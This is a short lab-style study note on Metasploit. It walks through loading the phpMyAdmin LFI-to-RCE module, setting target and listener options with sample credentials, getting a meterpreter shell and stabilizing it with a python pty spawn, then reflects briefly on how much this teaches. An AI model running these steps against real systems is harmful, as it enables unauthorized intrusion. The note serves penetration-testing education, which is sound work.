## Using Metasploit
### Starting metasploit
`sudo mfsconsole`

### Preparing an Exploit
* Useing the `use` command, set the exploit you will be using for the attack
* Example: `use exploit/multi/http/phpmyadmin_lfi_rce`

### Setting the Parameters 
* Use the `show options` command to see the full list of paramters.
* Example commands:
  * `set RHOST 10.0.5.32`
  * `set LHOST wg0`
  * `set LPORT 80`
  * `set USERNAME gandalf`
  * `set PASSWORD gl@mdr1ng`

### Running the Exploit
* Use `exploit` to start the sessions
* Assuming all the parameters are correct, after some starting responses you will see:
```
meterpreter > 
```
* Type `shell` to start the webshell
* Then stabilize the shell with python:
```
python -c 'import pty; pty.spawn("/bin/bash")'
```
* Alternantively, use `python3`

### Other information
* You can check your metasploit sessions with `show sessions` when outside of any sesssion 
* You can set payloads using the command `show payloads`, followed by 'set payloads' after selecting a payload

## Reflection
* Metasploit definitely makes this whole process a lot easier by doing all the heavy lifting for you
* However, this takes away a lot of the fun of cracking a box. You also miss out on some of the learning experience by just running metasploit, rather than interpreting the vulnerabilities to find the best solution. 
* In a practical sense, Metasploit is great, but less so so in an education sense.
